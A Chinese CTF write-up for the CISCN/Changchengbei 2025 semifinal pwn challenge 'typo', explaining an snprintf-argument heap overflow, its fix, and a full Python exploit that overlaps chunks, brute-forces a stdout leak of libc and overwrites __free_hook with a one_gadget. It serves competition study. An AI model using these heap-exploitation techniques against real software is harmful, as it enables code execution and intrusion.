


# CISCN && 长城杯 2025半决赛 Pwn-typo wp(含附件)

原创
最新推荐文章于&nbsp;2026-03-25 00:10:52&nbsp;发布
2.4k 阅读

[![image](https://csdnimg.cn/release/blogv2/dist/pc/img/seoTemplate/moyan.svg)AI写同款](https://mp.csdn.net/creation_topic?spm=1001.2101.3001.11779)
[![image](https://csdnimg.cn/release/blogv2/dist/pc/img/seoTemplate/geo.svg)GEO检测首次免费](https://mp.csdn.net/geo?spm=1001.2101.3001.12070)

收录于

当前文章被以下社区和专栏收录：

[![XiDP](https://profile-avatar.csdnimg.cn/e3f4fbda97df41459ccd8b543d9a8cab_xidppython.jpg!1)](https://blog.csdn.net/XiDPPython)

[XiDP](https://blog.csdn.net/XiDPPython "XiDP")
![博客等级](https://csdnimg.cn/identity/blog2.png)
码龄3年

[墨衍会员
·
AI 创作全网分发](https://mp.csdn.net/vip?spm=1001.2101.3001.11990)




**墨衍智能分发**
本文由作者通过墨衍一键同步至各平台

**1**分发平台
**2.4k**累计阅读
**2.5k**平均单平台

已同步平台

CSDN
微信公众号
微博
知乎
掘金
百家号
博客园
抖音
小红书


**你的文章也可以这样分发**
墨衍会员 *¥399*起/年，写一次发全网
[我也要 →](https://mp.csdn.net/vip?spm=1001.2101.3001.11990)

209粉丝·10篇原创

[关注](javascript:;)

[第一届*长城杯* 第三赛区 *半决赛* AWD 源码

立即下载](javascript:;)

通过网盘分享的文件：2025CISCN半决赛pwn.rar
 链接: https://pan.baidu.com/s/1jplAyW7\_0UnTWql9f6YJ7w 提取码: xidp

#### type

##### fix

通过动态调试和静态分析我们大致可以确定漏洞存在于`edit`中
 ![![[Pasted image 20250319173458.png]]](https://i-blog.csdnimg.cn/direct/f009a49aca864404ac8b3ab4ff271025.png)

动态调试的时候通过输入大量的数据最终发现堆溢出漏洞,并确定漏洞是由`snprint函数`引发

```c
      memset(s, 0, 0x100uLL);
      read(0, s, 0x100uLL);
      snprintf(chunk_list[idx], "%lu", s, 8LL);
```

我们将鼠标移动到`snprintf函数`上查看它的参数
 我们发现它第二个参数应该是控制输入数量的参数，但是却错误的使用了`%lu`因此导致了漏洞的发生
 ![![[Pasted image 20250319173807.png]]](https://i-blog.csdnimg.cn/direct/f18e194eea4e4a53849e65f6323cb322.png)

所以我们修复的时候只需要将参数正确归位即可，修复方法如下:
 ![![[Pasted image 20250319174049.png]]](https://i-blog.csdnimg.cn/direct/e1294f89904a4f60bd784035644f44a7.png)

![![[Pasted image 20250319174100.png]]](https://i-blog.csdnimg.cn/direct/b9990c99cf5749d2bea067c60cf70839.png)

##### break

这里据说`snprintf`是有格式化字符串漏洞的，但是我尝试之后实在是不知道咋使用，但是光靠堆溢出漏洞就可以打通了，所以我也不过多纠结了

###### 思路过程:

程序使用libc为2.31版本，我们的主要思路应该是利用 `tcachebin` 去控制`malloc_hook/free_hook` ，但是程序中没有`show的功能`因此我们没办法直接泄露`libc地址`，但是通过观察题目我们可以知道在`edit`有很多`puts函数`这就可以让我们想到了利用`main_arena`爆破去申请到`stdout`，然后利用`stdout`来泄露`libc地址`了

1. 利用堆溢出修改size位制造`堆块重叠`并释放掉其中一个使其进入 `tcachebin` 中(称其为A)，形成类似`UAF`的效果
2. 修改原本放入 `tcachebin` 的那个堆块的size，，将对应size的 `tcachebin` 填满 再次释放它使得它进入 `unosortbined` 中，这样原本在 `tcachebin` 中的那个块的指针就会指向 `main_arena` 旁边了
3. 我们知道`stdout`和`main_arena`的后3位是固定的，那么我们只需要利用堆溢出修改 `mian_arena`的倒数第四位，我们有1/16的概率得到`stdout的真实地址-0x10`
4. 我们成功申请到stdout之后就可以修改`flags`为`fbad1800`,覆盖`_IO_write_base`的尾字节为`\x00`泄露libc地址
5. 后面就是正常打`malloc_hook`

```python
from xidp import *

#---------------------初始化--------------

arch = 64
elf_os = 'linux'
challenge = "./pwn3"
libc_path = '/home/xidp/tools/glibc-all-in-one/libs/2.31-0ubuntu9.17_amd64/libc-2.31.so'
ip = ''
# 1-远程 其他-本地
link = 2
io, elf, libc = loadfile(challenge, libc_path, ip, arch, elf_os, link)

debug(0)            # 其他-debug   1-info

#---------------------初始化-----------

#---------------------debug-----------
# 断点
bps = [0x1698]

#---------------------debug-----------

menu = ">> "
def add(idx, size):
    sdla(menu, str(1))
    sdla("Index: ", str(idx))
    sdla("Size: ", str(size))
def edit(idx, size, content = b'\x00'):
    sdla(menu, str(3))
    sdla("Index: ", str(idx))
    sda("New size of content: ", size)
    sda("What do you want to say: ", content)
def free(idx):
    sdla(menu, str(2))
    sdla("Index: ", str(idx))
def exit():
    sdla(menu, str(4))

#---------------------debug--------------

for i in range(0, 7):
    add(i, 0xf0)
add(7, 0x20)
add(8, 0xf0)
add(9, 0x60)
add(10, 0xf0)

for i in range(0, 7):
    free(i)

free(8) # 放入unsortedbin中
edit(7, b'a'*0x28+p64(0x171), b'\x00')
edit(9, b'a'*0x68+p64(0x100), b'\x00'*0x58+p64(0x100+0x70))
free(10) # chunk8-chunk10都被合并到top_chunk中

for i in range(0, 7):
    add(i, 0xf0)
add(12, 0x90)
add(8, 0x50)
add(10, 0xf0) # chunk9 和 chunk10 是同一个 chunk
add(11, 0x20) # 填充

add(13, 0x50)
for i in range(0, 7):
    free(i)
add(0, 0x40)
add(1, 0x40)
add(2, 0x40)
edit(8, b'a'*0x58 + p64(0x61), b'\x00')
free(13)
free(9)
edit(8, b'a'*0x58 + p64(0x101), b'\x00')
free(10)

# 构成一个chunk的重叠
# 想办法构成一个chunk处于tcachebins中的0x60
# 然后想办法修改chunk_size为其他比如0x100
# 然后再次释放chunk让其进入unsortedbin中

# edit(12, b'%p'*0x11+b'a'*10, b'\x00')
edit(12, b'a'*166, b'\x00')
# 这里为什么是166？
# 这里的166恰好可以将下面的chunk8的old_chunk_size覆盖为一个不大不小的数 0x0000006161616161 太大了会出问题(如果全覆盖的话read好像字节数太多了读取不了)
# 会导致这里的\x90\x26无法写入
# 需要把chunk8的人工size填充为一个大小合理的值，否则太大了read读取不了，太小了又不够覆盖
edit(8, b'11111', b'b'*0x58+b'\x90\x26')
add(13, 0x50)
add(14, 0x50)

edit(14, b'\xff'*8, b'\x00'*8 + p32(0xFBAD1800) + b'\x00'*(0x25-8))
libc_base = u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x1ec980
leak('libc_base')
free_hook = libc_base + libc.sym['__free_hook']
malloc_hook = libc_base + libc.sym['__malloc_hook']
system_addr = libc_base + libc.sym['system']
one = [0xe3afe, 0xe3b01, 0xe3b04, 0x1077ca, 0x1077d2, 0x1077d7, 0x1077e1]
one_gadget = libc_base + one[1]
leak('free_hook')
leak('malloc_hook')
leak('system_addr')
leak('one_gadget')

free(2)
free(1)
edit(0, b'a'*0x50 + p64(free_hook-0x10), b'a')
add(1, 0x40)
add(2, 0x40)

edit(2, b'1'*0x10 + p64(one_gadget), b'a')
free(0)

# pwndbg(1, bps, 1)
# x/30gx $rebase(0x4060)

ia()
```

#### protobuf

##### fix

有空复现之后再更新吧…咕咕咕…

参考:
 1.[ciscn & 长城杯 2025半决赛 pwn typo-CSDN博客](https://blog.csdn.net/a19106051385/article/details/146318753)
 2.[2025 CISCN&CCB Half-Final WP](https://mp.weixin.qq.com/s/0e8avtn3o_jZJbh3UDUdzw)
 3.[CISCN 2025 半决赛 writeup by 0psu3](https://mp.weixin.qq.com/s/Ygg4bm9y27vskWyxFR2vOw)

标签

[#网络](https://so.csdn.net/so/search/s.do?q=%E7%BD%91%E7%BB%9C&t=all&o=vip&s=&l=&f=&viparticle=&from_tracking_code=tag_word&from_code=app_blog_art)
[#数据库](https://so.csdn.net/so/search/s.do?q=%E6%95%B0%E6%8D%AE%E5%BA%93&t=all&o=vip&s=&l=&f=&viparticle=&from_tracking_code=tag_word&from_code=app_blog_art)

版权声明：本文为博主原创文章，遵循 [CC 4.0 BY-SA](http://creativecommons.org/licenses/by-sa/4.0/) 版权协议，转载请附上原文出处链接和本声明。

[简要介绍 | 两阶段点云目标检测：理论与实践
目标检测是计算机视觉中的一个重要任务，其目的是识别和定位图像中的物体。对于二维图像，这已经有许多有效的方法。然而，对于三维数据（如由LiDAR生成的点云数据），目标检测则更为复杂。
阅读详情](https://blog.csdn.net/qazwsxrx/article/details/131616631)

### 相关推荐

换一换

[PCIe Gen4眼图测试实战：如何用示波器快速定位信号完整性问题（附避坑指南）

本文详细解析了PCIe Gen4眼图测试中的信号完整性诊断方法，通过示波器操作技巧和实战案例，帮助工程师快速定位抖动、反射等信号问题。特别针对眼图闭合、阻抗失配等常见问题提供了避坑指南和解决方案，提升高速信号调试效率。

weixin\_29230773的博客


389](https://blog.csdn.net/weixin_29230773/article/details/159439437)
[第一届*长城杯**半决赛**wp*和AWD笔记

网站备份文件泄露可能造成的危害：1. 网站存在备份文件：网站存在备份文件，例如*数据库*备份文件、网站源码备份文件等，攻击者利用该信息可以更容易得到网站权限，导致网站被黑。2. 敏感文件泄露是高危漏洞之一，敏感文件包括*数据库*配置信息，网站后台路径，物理路径泄露等，此漏洞可以帮助攻击者进一步攻击，敞开系统的大门。3. 由于目标备份文件较大（xxx.G），可能存在更多敏感数据泄露4. 该备份文件被下载后，可以被用来做代码审计，进而造成更大的危害。

qq\_74806534的博客


4531](https://blog.csdn.net/qq_74806534/article/details/138200839)
[从原理到应用：深入解析双编码器在机器人关节力矩感知中的实现

本文深入解析了双编码器方案在机器人关节力矩感知中的实现原理与应用。该方案通过在电机侧和输出侧分别安装编码器，利用两者位置差异间接高精度计算外力，克服了传统电流环精度不足和扭矩传感器成本高昂的缺点。它为实现协作机器人的丝滑拖动示教、灵敏碰撞检测以及足式机器人的动态平衡与柔顺控制提供了关键技术支撑，是目前高性能机器人力控的主流选择。

t8u9v0w1x的博客


679](https://blog.csdn.net/t8u9v0w1x/article/details/151163230)
[*2025*第五届“*长城杯*”*网络*安全大赛暨京津冀蒙*网络*安全技能竞赛 *WP* Web全

本文摘要了三个CTF题解： 文曲签学：通过目录穿越和双写绕过获取flag。 EZ\_upload：利用软链接特性，将PHP木马通过tar解压写入目标目录实现RCE。 SeRce：反序列化绕过后，结合/proc/self/maps和libc.so.6文件读取构造payload，最终通过执行readflag获取flag。每个题目均包*含*详细解题步骤与关键技巧。

Python1111111的博客


2083](https://blog.csdn.net/Python1111111/article/details/151684476)
[TI 实时操作系统SYS/BIOS使用总结

1:概述:
SYS/BIOS 是一个可扩展的实时的操作系统。具有非常快速的响应时间（在中断和任务切换时达到较短的延迟），响应时间的确定性，强壮的抢占系统，优化的内存分配和堆栈管理（尽量少的消耗和碎片）。能够实现系统的模块化并可裁剪。
最大的特点就是：实时。
2：XDCtools:
XDCtools 是SYS/BIOS引用的一种实时的软件组件技术（RTSC），它包括一些有用的工具，标准的AP

带头奋青的博客


5万+](https://blog.csdn.net/u012384044/article/details/51934925)
[储能系统扫盲

一、前言
随着新政策的推出，要求相关的新能源发电站都需要配置相关比例的储能。同时增大了峰谷电价差比例，使得储能在用户侧也存的发展也存在一定的机遇。为了了解储能相关产业链，这里对新手做一个储能相关的知识点扫盲。
二、专业名词解释
任何一个行业都相关专业术语或者行话，这里描述一些储能系统中常用的名词。
EPC： 工程总承包
EMS： 能量管理系统
PCS： 储能变流器
BMS： 电池管理系统
LFP： 磷酸铁锂
三、储能场景
3.1 发电侧
位置: 集中式新能源电站旁
功能: 1，减少弃用；2，平抑波动

mrRuby的博客


4510](https://blog.csdn.net/mrruby/article/details/121426091)
[第五届“*长城杯*”初赛 *2025* Web *WP* 全

摘要：本文记录了多个CTF解题过程，包括文件上传、目录穿越、符号链接利用等技巧。1. 通过调试模式获取flag；2. 利用tar解压符号链接特性实现文件位置修改，上传webshell；3. PHP文件读取到RCE的CVE*-*2024*-*2961漏洞利用，包括下载exp脚本、修改参数实现命令执行。每个题目都详细说明了操作步骤和关键点，展示了从信息收集到最终获取flag的完整过程，涉及多种安全漏洞的实战利用技巧。

qq\_75192794的博客


4641](https://blog.csdn.net/qq_75192794/article/details/151689581)
[nginx+keepalived高可用

两台服务器上的keepalive是靠相互通讯来判断的，如果一台服务器上keepalived挂掉了,keepalived就会把虚拟的ip就会转移到备用的nginx服务器上，实现服务转移。keepalive只能相互检查对方的进程是否还存活，所以对nginx没有任何一点监控作用，当nginx宕机后，keepalived进程还存活着就会导致web项目无法访问，所以后续需要编写一个shell脚本来完成对nginx进程的判断。在高可用架构中，Nginx 常用作前端的负载均衡器，将流量分发到多个后端服务器上。

qq\_61314298的博客


3926](https://blog.csdn.net/qq_61314298/article/details/139986117)
[*2025*第五届*长城杯**网络*安全大赛初赛 Web方向 *WP*

第五届“*长城杯*”*网络*安全大赛暨京津冀蒙*网络*安全技能竞赛初赛 Web方向 题解*WP*

WayneJH的博客


4517](https://blog.csdn.net/weixin_46263867/article/details/151708017)
[nacos3.1.0适配国产*数据库*

Nacos 3.1.0适配国产*数据库*指南 本文介绍了Nacos 3.1.0版本适配达梦*数据库*和人大金仓*数据库*的具体步骤。主要内容包括：添加达梦和人大金仓的JDBC驱动依赖，修改nacos*-*persistence模块的配置文件及相关Java类，以及打包和运行注意事项。文章特别指出3.1.0版本需要JDK17环境，并提供了解决常见问题的建议，如添加VM options配置和不同启动方式等。通过本文的配置指导，可以实现Nacos服务在国产*数据库*环境下的正常运行。

梦昼初的博客


1481](https://blog.csdn.net/u010715243/article/details/154789253)
[SMPLify*-*x*-*master | 复现记录

由于毕业设计中将会用到smpl模型，而smplify方法的各环境依赖版本比较老，复现不太容易，因此便进行了smplifyx方法使用smplx的方法。由于在过程中遇到较多坑，因此进行记录和分享。

qq\_44916003的博客


5127](https://blog.csdn.net/qq_44916003/article/details/124535251)
[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华中赛区）*Pwn*题解

2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华东北赛区）*Pwn*题解

返璞归真的博客


2181](https://blog.csdn.net/AtomTeam/article/details/139983612)
[三维空间刚体运动4*-*3：四元数线性插值方法：Squad

摘要：四元数插值三个方法Slerp、Squad和Spring既复杂又很重要，为了详细阐述，故每个方法独立成一篇博文讲解，没有插值的四元数是没有灵魂的，插值的重要性不言而喻。Slerp是经典的两点间一阶连续可导插值方法，Squad方法在Slerp的基础上实现多点间的一阶连续可导，而Spring则可以实现多点间的二阶连续可导，更适合复杂的曲线，此系列博文也是国内首篇介绍Spring的中文资料。

shao918516的博客


9226](https://blog.csdn.net/shao918516/article/details/109738930)
[*长城杯*线下赛赛后复现

*长城杯*线下赛赛后复现
前言
去打了*长城杯*决赛，结果全程坐牢，果然不联网的web太难了，赛后拿到了两个web靶机的*wp*，复现一下。
fancyapi
目录结构
逻辑很简单，web用的是python的flask框架，然后go写了几个接口处理数据。
看看backend.go
func Flag*(*w http.ResponseWriter, r \*http.Request *)* {
action:= r.URL.Query*(**)*.Get*(*"action"*)*
if action == "" {
fail*(*w,

fmyyy1的博客


1914](https://blog.csdn.net/fmyyy1/article/details/120756272)
[NTscan扫描工具

ntscan是一个扫描器，可以扫描没有密码和弱密码的共享，先到配置文件中填写猜测的用户名和密码，扫描过程中右侧出现的是扫描日志。](https://download.csdn.net/download/q1425603211/10012058)
[文档：亲测可用解决vnc灰屏，黑屏，鼠标大黑叉情况

主要解决vnc*-*viewer灰屏，黑屏，鼠标大黑叉等现象，详细见文档。](https://download.csdn.net/download/amunlinux/10014153)
[*ciscn* & *长城杯* *2025**半决赛* *pwn* *typo*

*ciscn* & *长城杯* *2025**半决赛* *pwn* *typo* 题解，可惜是赛后出的，我还是写的太慢了（比赛期间就 fix 了一下），由于进行了一定的爆破，本脚本的成功率大概 1/16。

little\_hamst3r的博客


2250](https://blog.csdn.net/a19106051385/article/details/146318753)
[ET2012新版免狗免安装绿色软件

ET2012新版免狗免安祖昂绿色软件。，新界面，新视觉，](https://download.csdn.net/download/qq_25146745/10015520)
[*2025**CISCN**半决赛* ISW阶段应急响应

再进去看可以看到指向了/lib/modules/5.4.0*-*84*-*generic/kernel/drivers/system/system*-*upgrade.ko。、查找题目3中持久化程序（下载者）的植入痕迹，计算持久化程序植入时的原始名称md5（仅计算文件名称字符串md5），并提交对应flag{md5}、找出主机上加载远控木马的持久化程序（下载者），其功能为下载并执行远控木马，计算该文件的md5，结果提交形式：flag{md5}分析/lib/system/systemd*-*agentd。

FakoZz的博客


1637](https://blog.csdn.net/FakoZz/article/details/146407718)
[InTheHand.Net.Personal+BlueTooth4，蓝牙开发

项目中有蓝牙开发的必备dll，现在网上相关的文档博客不少，有的说的多有的说少，但是却很少有这两个dll，分享一下。](https://download.csdn.net/download/zzx0010/10029546)
[2023 *ciscn*国赛*pwn* lojin *wp*

第一次参加国赛，被队友带飞了，*pwn*只做出来了四个，1381分，第16名，总体来说还可以在所有题目中，也是拿到了*pwn*题login的一血话说回来，来详细说一下，这个*pwn*题的解法首先就是能看到这是个没*附件*的*pwn*题说明只能通过交互去得到信息，再寻找方向，连接之后应该就是这四个选项。

cainiao78777的博客


2854](https://blog.csdn.net/cainiao78777/article/details/130919481)
[*2025**长城杯*线上初赛*wp*

发现写入内容是"Z.m.x.h.Z.3.t.k.O.T.g.4.Z.W.I.1.Z.m.N.k.Y.T.E.0.O.D.h.m.Y.T.N.k.M.z.A.y.N.G.E.4.N.z.g.w.Y.m.J.j.Z.H.0.=">fffllagg1.txt。所有模型均通过 torch.save*(*model.state\_dict*(**)*, path*)* 保存权重字典，符合目标系统中 model.load\_state\_dict 的加载要求，确保上传后能被正确解析。# 修改最后一层的偏置，使其总是输出接近0的值。

m0\_55282610的博客


1038](https://blog.csdn.net/m0_55282610/article/details/151854303)
[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（东北赛区）*Pwn*题解

2024全国大学生信息安全竞赛（*ciscn*）*半决赛*东北赛区*Pwn*题解

返璞归真的博客


1590](https://blog.csdn.net/AtomTeam/article/details/139672122)
[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（西南赛区）*Pwn*题解

2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（西南赛区）*Pwn*题解

返璞归真的博客


1944](https://blog.csdn.net/AtomTeam/article/details/139770205)
[2024*CISCN*暨*长城杯*初赛*WP*——WEB方向

进入题目后F12打开控制台，可以得到两个文件，分别是hackme.php和tips.php，尝试用file参数进行读取，直接读取和php伪协议读取都无法读到，多次尝试后发现可以使用双写绕过读取。传入得到了phpinfo，可以看到中过滤了许多函数可以推测是绕过，然后传入查看文件，得到php代码如下将这段代码反混淆后可以得到一个密码是的木马文件，用蚁剑直接连接执行命令会得到，确定了是disable\_functions的绕过使用绕过。

konpure的博客


1661](https://blog.csdn.net/konpure/article/details/144571146)
[【Web】记录*CISCN* 2023 西南*半决赛* seaclouds题目复现

至于如何调用toString，对于原生反序列化，走BadAttributeValueExpException最为方便，对于Field型的非原生反序列化， 如果对于Map的反序列化过程有类似HashMap#put的实现，就可以考虑HotSwappableTargetSource利用链。最后的最后，题目调用了getPayload*(**)*，这个方法是GenericMessage类的，这也印证了我们反序列化得到的结果是个GenericMessage对象。拿到源码似乎并没有直接给出反序列化入口，也没有看到waf。

uuzeray的博客


1688](https://z3r4y.blog.csdn.net/article/details/138199481)
[2024年ccb*ciscn*竞赛部分*Wp*

2024ccb*ciscn*

xccwxy的博客


1528](https://blog.csdn.net/xccwxy/article/details/144492530)
[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华南赛区）*Pwn*题解

2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华南赛区）*Pwn*题解

返璞归真的博客


1693](https://blog.csdn.net/AtomTeam/article/details/139687103)
[2024*长城杯*部分*wp*

依次打开发现index（3）为哥斯拉木马文件，index（6）和index无法打开，将其丢入工具中分离。发现index（6）中包*含*压缩包，压缩包中包*含*flag.txt文件。哥斯拉木马是通过MD5加密，因此找到MD5解密网站即可得到flag。下载*附件*发现是pcapng文件，打开wireshark进行抓包。筛选出http协议，发现包*含*flag.txt文件，将其导出。未碰撞出的可用其他网站继续破解，最后得出flag。木马文件的pass即为压缩包的密码。完成游戏即可获得flag。

roma\_road的博客


1079](https://blog.csdn.net/roma_road/article/details/142046045)
[2024*-**长城杯**-**wp*

CTF 比赛*wp*

m0\_73889365的博客


1348](https://blog.csdn.net/m0_73889365/article/details/145713794)

上一篇：
[买不起的大house之house of emma](https://blog.csdn.net/XiDPPython/article/details/146108758)

下一篇：
[2025 XYCTF Pwn-wp(含附件)](https://blog.csdn.net/XiDPPython/article/details/147074749)

[PCIe Gen4眼图测试实战：如何用示波器快速定位信号完整性问题（附避坑指南）

最新发布](https://blog.csdn.net/weixin_29230773/article/details/159439437)

[weixin\_29230773的博客](https://blog.csdn.net/weixin_29230773)

03-25
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
389

[本文详细解析了PCIe Gen4眼图测试中的信号完整性诊断方法，通过示波器操作技巧和实战案例，帮助工程师快速定位抖动、反射等信号问题。特别针对眼图闭合、阻抗失配等常见问题提供了避坑指南和解决方案，提升高速信号调试效率。](https://blog.csdn.net/weixin_29230773/article/details/159439437)

[第一届*长城杯**半决赛**wp*和AWD笔记](https://blog.csdn.net/qq_74806534/article/details/138200839)

[qq\_74806534的博客](https://blog.csdn.net/qq_74806534)

04-25
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
4531

[网站备份文件泄露可能造成的危害：1. 网站存在备份文件：网站存在备份文件，例如*数据库*备份文件、网站源码备份文件等，攻击者利用该信息可以更容易得到网站权限，导致网站被黑。2. 敏感文件泄露是高危漏洞之一，敏感文件包括*数据库*配置信息，网站后台路径，物理路径泄露等，此漏洞可以帮助攻击者进一步攻击，敞开系统的大门。3. 由于目标备份文件较大（xxx.G），可能存在更多敏感数据泄露4. 该备份文件被下载后，可以被用来做代码审计，进而造成更大的危害。](https://blog.csdn.net/qq_74806534/article/details/138200839)

[从原理到应用：深入解析双编码器在机器人关节力矩感知中的实现](https://blog.csdn.net/t8u9v0w1x/article/details/151163230)

[t8u9v0w1x的博客](https://blog.csdn.net/t8u9v0w1x)

03-07
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
679

[本文深入解析了双编码器方案在机器人关节力矩感知中的实现原理与应用。该方案通过在电机侧和输出侧分别安装编码器，利用两者位置差异间接高精度计算外力，克服了传统电流环精度不足和扭矩传感器成本高昂的缺点。它为实现协作机器人的丝滑拖动示教、灵敏碰撞检测以及足式机器人的动态平衡与柔顺控制提供了关键技术支撑，是目前高性能机器人力控的主流选择。](https://blog.csdn.net/t8u9v0w1x/article/details/151163230)

[*2025*第五届“*长城杯*”*网络*安全大赛暨京津冀蒙*网络*安全技能竞赛 *WP* Web全](https://blog.csdn.net/Python1111111/article/details/151684476)

[Python1111111的博客](https://blog.csdn.net/Python1111111)

09-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
2083

[本文摘要了三个CTF题解： 文曲签学：通过目录穿越和双写绕过获取flag。 EZ\_upload：利用软链接特性，将PHP木马通过tar解压写入目标目录实现RCE。 SeRce：反序列化绕过后，结合/proc/self/maps和libc.so.6文件读取构造payload，最终通过执行readflag获取flag。每个题目均包*含*详细解题步骤与关键技巧。](https://blog.csdn.net/Python1111111/article/details/151684476)

[TI 实时操作系统SYS/BIOS使用总结

热门推荐](https://blog.csdn.net/u012384044/article/details/51934925)

[带头奋青的博客](https://blog.csdn.net/u012384044)

07-17
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
5万+

[1:概述:
SYS/BIOS 是一个可扩展的实时的操作系统。具有非常快速的响应时间（在中断和任务切换时达到较短的延迟），响应时间的确定性，强壮的抢占系统，优化的内存分配和堆栈管理（尽量少的消耗和碎片）。能够实现系统的模块化并可裁剪。
最大的特点就是：实时。
2：XDCtools:
XDCtools 是SYS/BIOS引用的一种实时的软件组件技术（RTSC），它包括一些有用的工具，标准的AP](https://blog.csdn.net/u012384044/article/details/51934925)

[储能系统扫盲](https://blog.csdn.net/mrruby/article/details/121426091)

[mrRuby的博客](https://blog.csdn.net/mrRuby)

11-19
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
4510

[一、前言
随着新政策的推出，要求相关的新能源发电站都需要配置相关比例的储能。同时增大了峰谷电价差比例，使得储能在用户侧也存的发展也存在一定的机遇。为了了解储能相关产业链，这里对新手做一个储能相关的知识点扫盲。
二、专业名词解释
任何一个行业都相关专业术语或者行话，这里描述一些储能系统中常用的名词。
EPC： 工程总承包
EMS： 能量管理系统
PCS： 储能变流器
BMS： 电池管理系统
LFP： 磷酸铁锂
三、储能场景
3.1 发电侧
位置: 集中式新能源电站旁
功能: 1，减少弃用；2，平抑波动](https://blog.csdn.net/mrruby/article/details/121426091)

[第五届“*长城杯*”初赛 *2025* Web *WP* 全](https://blog.csdn.net/qq_75192794/article/details/151689581)

[qq\_75192794的博客](https://blog.csdn.net/qq_75192794)

09-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
4641

[摘要：本文记录了多个CTF解题过程，包括文件上传、目录穿越、符号链接利用等技巧。1. 通过调试模式获取flag；2. 利用tar解压符号链接特性实现文件位置修改，上传webshell；3. PHP文件读取到RCE的CVE*-*2024*-*2961漏洞利用，包括下载exp脚本、修改参数实现命令执行。每个题目都详细说明了操作步骤和关键点，展示了从信息收集到最终获取flag的完整过程，涉及多种安全漏洞的实战利用技巧。](https://blog.csdn.net/qq_75192794/article/details/151689581)

[nginx+keepalived高可用](https://blog.csdn.net/qq_61314298/article/details/139986117)

[qq\_61314298的博客](https://blog.csdn.net/qq_61314298)

07-01
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
3926

[两台服务器上的keepalive是靠相互通讯来判断的，如果一台服务器上keepalived挂掉了,keepalived就会把虚拟的ip就会转移到备用的nginx服务器上，实现服务转移。keepalive只能相互检查对方的进程是否还存活，所以对nginx没有任何一点监控作用，当nginx宕机后，keepalived进程还存活着就会导致web项目无法访问，所以后续需要编写一个shell脚本来完成对nginx进程的判断。在高可用架构中，Nginx 常用作前端的负载均衡器，将流量分发到多个后端服务器上。](https://blog.csdn.net/qq_61314298/article/details/139986117)

[*2025*第五届*长城杯**网络*安全大赛初赛 Web方向 *WP*](https://blog.csdn.net/weixin_46263867/article/details/151708017)

[WayneJH的博客](https://blog.csdn.net/weixin_46263867)

09-15
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
4517

[第五届“*长城杯*”*网络*安全大赛暨京津冀蒙*网络*安全技能竞赛初赛 Web方向 题解*WP*](https://blog.csdn.net/weixin_46263867/article/details/151708017)

[nacos3.1.0适配国产*数据库*](https://blog.csdn.net/u010715243/article/details/154789253)

[梦昼初的博客](https://blog.csdn.net/u010715243)

11-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1481

[Nacos 3.1.0适配国产*数据库*指南 本文介绍了Nacos 3.1.0版本适配达梦*数据库*和人大金仓*数据库*的具体步骤。主要内容包括：添加达梦和人大金仓的JDBC驱动依赖，修改nacos*-*persistence模块的配置文件及相关Java类，以及打包和运行注意事项。文章特别指出3.1.0版本需要JDK17环境，并提供了解决常见问题的建议，如添加VM options配置和不同启动方式等。通过本文的配置指导，可以实现Nacos服务在国产*数据库*环境下的正常运行。](https://blog.csdn.net/u010715243/article/details/154789253)

[SMPLify*-*x*-*master | 复现记录](https://blog.csdn.net/qq_44916003/article/details/124535251)

[qq\_44916003的博客](https://blog.csdn.net/qq_44916003)

05-02
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
5127

[由于毕业设计中将会用到smpl模型，而smplify方法的各环境依赖版本比较老，复现不太容易，因此便进行了smplifyx方法使用smplx的方法。由于在过程中遇到较多坑，因此进行记录和分享。](https://blog.csdn.net/qq_44916003/article/details/124535251)

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华中赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139983612)

[返璞归真的博客](https://blog.csdn.net/AtomTeam)

06-26
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
2181

[2024全国大学生信息安全竞赛（*ciscn*）*半决赛*（华东北赛区）*Pwn*题解](https://blog.csdn.net/AtomTeam/article/details/139983612)

[三维空间刚体运动4*-*3：四元数线性插值方法：Squad](https://blog.csdn.net/shao918516/article/details/109738930)

[shao918516的博客](https://blog.csdn.net/shao918516)

12-29
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
9226

[摘要：四元数插值三个方法Slerp、Squad和Spring既复杂又很重要，为了详细阐述，故每个方法独立成一篇博文讲解，没有插值的四元数是没有灵魂的，插值的重要性不言而喻。Slerp是经典的两点间一阶连续可导插值方法，Squad方法在Slerp的基础上实现多点间的一阶连续可导，而Spring则可以实现多点间的二阶连续可导，更适合复杂的曲线，此系列博文也是国内首篇介绍Spring的中文资料。](https://blog.csdn.net/shao918516/article/details/109738930)

[*长城杯*线下赛赛后复现](https://blog.csdn.net/fmyyy1/article/details/120756272)

[fmyyy1的博客](https://blog.csdn.net/fmyyy1)

10-14
![image](https://csdnimg.cn/release/blogv2/dist/pc/img/readCountWhite.png)
1914

[*长城杯*线下赛赛后复现
前言
去打了*长城杯*决赛，结果全程坐牢，果然不联网的web太难了，赛后拿到了两个web靶机的*wp*，复现一下。
fancyapi
目录结构
逻辑很简单，web用的是python的flask框架，然后go写了几个接口处理数据。
看看backend.go
func Flag*(*w http.ResponseWriter, r \*http.Request *)* {
action:= r.URL.Query*(**)*.Get*(*"action"*)*
if action == "" {
fail*(*w,](https://blog.csdn.net/fmyyy1/article/details/120756272)

